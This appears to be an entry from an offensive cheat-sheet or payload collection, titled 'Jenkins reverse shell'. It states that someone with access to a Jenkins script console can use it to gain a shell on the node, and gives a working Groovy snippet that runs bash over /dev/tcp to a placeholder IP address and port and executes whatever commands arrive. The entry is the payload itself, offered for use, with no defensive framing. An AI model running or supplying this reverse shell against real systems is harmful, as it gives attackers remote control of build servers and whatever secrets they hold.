---
name: "Jenkins reverse shell"
url: ""
tagline: "Jenkins shell command"
order: 9
added: 2022-10-12
---

If you gain access to a jenkins script console you can use this to gain a reverse shell on the node.

```jenkins
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/IP_ADDRESS/PORT;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```
